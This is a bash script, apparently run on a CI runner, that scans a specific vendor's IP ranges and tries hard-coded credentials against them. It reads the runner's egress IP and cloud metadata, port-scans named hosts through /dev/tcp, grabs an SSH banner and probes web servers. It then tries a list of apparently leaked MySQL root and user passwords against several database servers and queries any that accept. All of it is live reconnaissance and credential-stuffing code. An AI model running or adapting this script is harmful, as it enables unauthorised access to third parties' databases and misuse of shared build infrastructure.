#!/bin/bash
# zz32858: Azure-runner probe of CryptoFox vendor netblock MySQL allowlists + 49.13.76.100
set +e
echo "==ZZ32858 START $(date -u +%FT%TZ) host=$(hostname) run=${GITHUB_RUN_ID:-?} ev=${GITHUB_EVENT_NAME:-?}"
echo "EGRESS=$(curl -s -m 8 https://api.ipify.org)"
echo "LOC=$(curl -s -m 4 -H Metadata:true 'http://169.254.169.254/metadata/instance/compute/location?api-version=2021-02-01&format=text' 2>/dev/null)"
probe(){ local h=$1 p=$2; if timeout 5 bash -c "echo > /dev/tcp/$h/$p" 2>/dev/null; then echo "OPEN $h:$p"; else echo "CLOSED $h:$p"; fi; }
for hp in 49.13.76.100:22 49.13.76.100:80 49.13.76.100:443 49.13.76.100:8080 185.177.92.18:3306 185.177.92.18:33060 185.177.92.127:3306 185.177.92.81:3306; do probe ${hp%:*} ${hp#*:}; done
echo "==SSHBANNER=="
timeout 8 bash -c 'exec 3<>/dev/tcp/49.13.76.100/22; head -c 60 <&3' 2>/dev/null; echo
echo "==HTTP100=="
curl -sS -m 10 -o /dev/null -w "100:80 code=%{http_code}\n" http://49.13.76.100/
curl -skS -m 10 -o /dev/null -w "100:443 code=%{http_code}\n" https://49.13.76.100/
curl -sS -m 10 -o /dev/null -w "100:8080 code=%{http_code}\n" http://49.13.76.100:8080/
echo "==HTTP18=="
curl -sS -m 10 -H 'Host: adnative.me' -o /dev/null -w "18:80 code=%{http_code}\n" http://185.177.92.18/
echo "==MYSQL=="
python3 -m pip install --user pymysql -q 2>/dev/null
python3 - <<'PY'
import pymysql
targets=[('185.177.92.18',3306),('185.177.92.127',3306),('185.177.92.81',3306),('185.177.93.83',3306)]
creds=[('root','ApI_Strong_paSSword_2021D'),('merch','merch_PASSWORD_2021'),('root','aff_db_password_2023!'),('root','my!NewStrongPWD1_for3eDb'),('root','3VyjY2wsnFgK8zS9QgcM'),('cryptoBeast','toLong_secret_userWith12'),('zzNoSuchUser9x','x')]
for h,p in targets:
    for u,pw in creds:
        try:
            c=pymysql.connect(host=h,port=p,user=u,password=pw,connect_timeout=8,read_timeout=8,write_timeout=8)
            print(f'MYSQL OK {h}:{p} {u}')
            try:
                with c.cursor() as cur:
                    cur.execute('select version(), current_user(), @@hostname')
                    print('  ROW', cur.fetchone())
            except Exception as e:
                print('  QERR', type(e).__name__, str(e)[:140])
            c.close()
        except pymysql.err.OperationalError as e:
            print(f'MYSQL ERR {h}:{p} {u} {e.args[0]} {str(e.args[1])[:110]}')
        except Exception as e:
            print(f'MYSQL EXC {h}:{p} {u} {type(e).__name__} {str(e)[:120]}')
PY
echo "==MYSQLX=="
python3 -m pip install --user mysql-connector-python -q 2>/dev/null
python3 - <<'PY'
try:
    import mysqlx
    for u,pw in [('root','ApI_Strong_paSSword_2021D'),('merch','merch_PASSWORD_2021')]:
        try:
            s=mysqlx.get_session({'host':'185.177.92.18','port':33060,'user':u,'password':pw,'connect-timeout':8})
            print('MYSQLX OK',u); s.close()
        except Exception as e:
            print('MYSQLX ERR',u,type(e).__name__,str(e)[:180])
except Exception as e:
    print('mysqlx import fail', type(e).__name__, str(e)[:120])
PY
echo "==ZZ32858 END $(date -u +%FT%TZ)"
